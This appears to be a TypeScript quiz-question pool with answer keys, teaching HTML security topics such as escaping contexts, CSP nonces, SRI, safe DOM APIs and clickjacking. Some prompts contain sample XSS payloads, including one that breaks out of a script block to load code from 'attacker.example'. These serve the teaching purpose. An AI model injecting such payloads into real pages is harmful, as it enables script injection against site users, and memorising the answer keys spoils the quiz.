import type { DesignPool } from "../../quiz-types";

export const pool: DesignPool = {
  questions: [
    {
      id: "htmlsec-unquoted-attribute",
      chapter: "html-security",
      level: "advanced",
      skill: "diagnose",
      section: "escaping-for-each-context",
      kind: "single",
      prompt:
        "<p>A template writes <code>&lt;img alt=</code> + <code>escapeAttr(caption)</code> + <code>&gt;</code>, where <code>escapeAttr</code> encodes <code>&amp; &lt; &gt; \" '</code>. A caption of <code>cat onerror=alert(1)</code> makes a handler run. Why did escaping not help?</p>",
      choices: [
        {
          id: "a",
          text: "escapeAttr must also encode = signs, which is the only character an attribute value cannot hold.",
          why: "An equals sign inside a quoted value is harmless. The caption gets out because nothing separates the value from the next attribute except a space.",
        },
        {
          id: "b",
          text: "The value is unquoted, so the space ends it and the rest becomes a new attribute.",
          why: "In the unquoted attribute state whitespace ends the value, and the escaper leaves spaces alone. Quoting the attribute makes the same escaper sufficient.",
        },
        {
          id: "c",
          text: "The browser decodes the entities before parsing the tag, which undoes the escaping.",
          why: "References are decoded inside the value after the tokenizer has found where the value ends, so they cannot create a new attribute. No entity was even involved here.",
        },
        {
          id: "d",
          text: "img is a void element, and void elements run handlers in their alt text by design.",
          why: "alt is plain text on every element. The onerror attribute ran because the parser saw it as a separate attribute, not because of the element type.",
        },
      ],
      answer: "b",
    },
    {
      id: "htmlsec-json-in-script",
      chapter: "html-security",
      level: "advanced",
      skill: "concept",
      section: "script-and-style-blocks",
      kind: "single",
      prompt:
        "<p>A server renders <code>&lt;script&gt;window.user = &lt;%= JSON.stringify(user) %&gt;;&lt;/script&gt;</code>. A user's bio contains <code>&lt;/script&gt;&lt;script src=//attacker.example/x.js&gt;&lt;/script&gt;</code>. What is the smallest correct fix?</p>",
      choices: [
        {
          id: "a",
          text: "HTML-escape the JSON before writing it, so the angle brackets become &amp;lt; and &amp;gt;.",
          why: "Script content is raw text and is never entity-decoded, so the bio would arrive in JavaScript as the literal characters &amp;lt;/script&amp;gt; and the data would be corrupted.",
        },
        {
          id: "b",
          text: "Nothing is needed: JSON.stringify quotes the bio, and a quoted string cannot end the script.",
          why: "The HTML tokenizer ends the element at the first &lt;/script it sees, before JavaScript runs, so being inside a JS string gives no protection.",
        },
        {
          id: "c",
          text: "Replace every &lt; in the JSON output with \\u003c before writing it into the page.",
          why: "The tokenizer can no longer see an end tag, and both JSON.parse and the JS parser read \\u003c back as &lt;, so the data is unchanged.",
        },
        {
          id: "d",
          text: "Strip the word script from the bio when it is saved, case-insensitively, and keep the rest.",
          why: "Filtering on input mangles real text, misses other payloads and does nothing for the next field that holds the same characters. The fix belongs at output, for this context.",
        },
      ],
      answer: "c",
    },
    {
      id: "htmlsec-unsafe-inline-ignored",
      chapter: "html-security",
      level: "advanced",
      skill: "diagnose",
      section: "content-security-policy-from-the-html-side",
      kind: "single",
      prompt:
        "<p>A team adds <code>script-src 'nonce-{random}' 'unsafe-inline'</code> and puts the nonce on every script tag. The scripts run, but every <code>&lt;button onclick=\"...\"&gt;</code> on the site stops working. What explains it?</p>",
      choices: [
        {
          id: "a",
          text: "A nonce in the policy makes the browser ignore 'unsafe-inline', and handlers cannot carry a nonce.",
          why: "That is the CSP Level 3 rule, built so strict policies stay strict while old browsers fall back. The fix is to move the handlers into addEventListener.",
        },
        {
          id: "b",
          text: "The nonce must also be written on each button as nonce=, which the team forgot to do.",
          why: "Only script and style elements are checked against nonces. A nonce attribute on a button does nothing for its onclick attribute.",
        },
        {
          id: "c",
          text: "'unsafe-inline' applies only to style elements, so it never covered the handlers in the first place.",
          why: "In script-src, 'unsafe-inline' does allow inline scripts and handlers when no nonce or hash is present. Here the nonce switched it off.",
        },
        {
          id: "d",
          text: "The nonce changes on every response, so handlers written into cached HTML no longer match it.",
          why: "Handlers are never matched against nonces at all, cached or not. Caching is a real nonce problem, but not this one.",
        },
      ],
      answer: "a",
    },
    {
      id: "htmlsec-sri-crossorigin",
      chapter: "html-security",
      level: "advanced",
      skill: "diagnose",
      section: "subresource-integrity",
      kind: "single",
      prompt:
        '<p>A page adds <code>integrity="sha384-..."</code> to <code>&lt;script src="https://cdn.example/lib@2.1.0/lib.js"&gt;</code>. The hash is correct for the file, yet the script is now blocked, and the console says the resource must be CORS-enabled. What is missing?</p>',
      choices: [
        {
          id: "a",
          text: "A sha256 value next to the sha384 one, because browsers check the weakest algorithm first.",
          why: "Browsers use the strongest algorithm present, and one correct sha384 value is enough. The message points at CORS, not at the hash list.",
        },
        {
          id: "b",
          text: "A matching hash in the page's script-src directive, since integrity and CSP must agree before a script runs.",
          why: "SRI and CSP are separate checks. A CSP hash source is not required for an external script to pass its integrity check.",
        },
        {
          id: "c",
          text: 'type="module" on the tag, because classic scripts are fetched in a mode that skips integrity checks.',
          why: "Classic scripts support integrity too. What matters is the request mode, which the crossorigin attribute sets.",
        },
        {
          id: "d",
          text: 'crossorigin="anonymous" on the tag, and the CDN answering with Access-Control-Allow-Origin.',
          why: "Without crossorigin the request is no-cors and the response opaque, so the browser cannot read the bytes to hash them and blocks the script.",
        },
      ],
      answer: "d",
    },
    {
      id: "htmlsec-text-sinks",
      chapter: "html-security",
      level: "advanced",
      skill: "concept",
      section: "innerhtml-and-the-safer-dom-apis",
      kind: "multi",
      prompt:
        "<p>A chat widget shows each message's <code>author</code> string, which users choose freely. Which of these put <code>author</code> into the page without it ever being parsed as HTML? Choose every one that does.</p>",
      choices: [
        {
          id: "a",
          text: "<code>span.textContent = author</code>",
          why: "textContent replaces the children with one text node; no parser is involved.",
        },
        {
          id: "b",
          text: '<code>li.insertAdjacentHTML("beforeend", author)</code>',
          why: "insertAdjacentHTML parses its string as HTML, exactly like innerHTML, so markup in author becomes elements and handlers.",
        },
        {
          id: "c",
          text: '<code>li.append("By ", author)</code>',
          why: "append turns string arguments into text nodes, so both strings stay text.",
        },
        {
          id: "d",
          text: '<code>li.outerHTML = "&lt;li&gt;" + author + "&lt;/li&gt;"</code>',
          why: "outerHTML parses the whole string, so author is element content with nothing escaped.",
        },
        {
          id: "e",
          text: '<code>img.setAttribute("alt", author)</code>',
          why: "setAttribute stores the string as the attribute's value without parsing, and alt is inert text. It would not be safe for href or an on* attribute.",
        },
      ],
      answers: ["a", "c", "e"],
    },
    {
      id: "htmlsec-rich-text",
      chapter: "html-security",
      level: "advanced",
      skill: "tradeoff",
      section: "sanitising-html-you-have-to-accept",
      kind: "single",
      prompt:
        "<p>A forum lets users format posts with bold, italic, lists and links. The posts are stored as HTML and shown on thread pages. Which approach keeps the formatting and is safe to rely on?</p>",
      choices: [
        {
          id: "a",
          text: "Escape the whole post with an HTML escaper and insert it with innerHTML on every thread page.",
          why: "That is safe, but users see the tags as text: the formatting the feature exists for is gone.",
        },
        {
          id: "b",
          text: "Run each post through an allowlist sanitiser (setHTML or DOMPurify) as it is inserted.",
          why: "Parsing with the real parser and keeping only listed elements and attributes keeps formatting and drops scripts, handlers and javascript: URLs, with no gap before insertion.",
        },
        {
          id: "c",
          text: "Remove script tags with a regular expression when the post is saved, then trust the stored HTML.",
          why: "A regex misses handlers such as onerror, odd casing and parser recovery, and anything that edits the stored string later can reopen the hole.",
        },
        {
          id: "d",
          text: "Keep innerHTML and rely on a CSP with 'unsafe-inline' removed to block any script in posts.",
          why: "CSP is the seat belt, not the fix: injected markup can still restyle the page, phish with forms or leak data through dangling markup.",
        },
      ],
      answer: "b",
    },
    {
      id: "htmlsec-csp-rollout",
      chapter: "html-security",
      level: "advanced",
      skill: "sequence",
      section: "content-security-policy-from-the-html-side",
      kind: "order",
      prompt:
        "<p>An older server-rendered site has inline scripts and dozens of <code>onclick</code> attributes. Put the steps for moving it to a strict nonce-based CSP in an order that never breaks the live site.</p>",
      items: [
        {
          id: "nonce",
          text: "Generate a fresh random nonce per response and add it to every script tag the templates write",
        },
        { id: "handlers", text: "Move inline onclick handlers and javascript: links into addEventListener code" },
        { id: "report", text: "Send the strict policy in a Content-Security-Policy-Report-Only header" },
        { id: "fix", text: "Read the violation reports and fix what they show" },
        { id: "enforce", text: "Switch the same policy to the enforcing Content-Security-Policy header" },
      ],
      why: "The markup has to be ready before the policy can pass: nonces on the scripts and no handlers that could never carry one. Report-only then shows what was missed without blocking anything, and only after the reports are clean is it safe to enforce.",
    },
    {
      id: "htmlsec-clickjacking-meta",
      chapter: "html-security",
      level: "advanced",
      skill: "concept",
      section: "frames-sandbox-and-clickjacking",
      kind: "single",
      prompt:
        '<p>A static site on a host that cannot set headers adds <code>&lt;meta http-equiv="Content-Security-Policy" content="frame-ancestors \'none\'"&gt;</code> to stop clickjacking. A tester still frames the page from another site. Why?</p>',
      choices: [
        {
          id: "a",
          text: "frame-ancestors needs 'self' rather than 'none' for any page served from a static host.",
          why: "'none' is a valid value that forbids every ancestor. The value is fine; the delivery is the problem.",
        },
        {
          id: "b",
          text: "The meta tag must come after the body, because framing is decided once the page has loaded.",
          why: "Meta policies only work inside the head, and frame-ancestors is not honoured there at all.",
        },
        {
          id: "c",
          text: "Browsers ignore frame-ancestors in a meta tag; it works only as a response header.",
          why: "The CSP spec excludes frame-ancestors from meta delivery, and Chrome logs that it is ignored. It needs a header, or X-Frame-Options for old browsers, also a header.",
        },
        {
          id: "d",
          text: "The tester's frame uses sandbox, which disables the framed page's whole Content Security Policy.",
          why: "Sandboxing restricts the framed page further; it never switches off that page's own policy.",
        },
      ],
      answer: "c",
    },
  ],
};
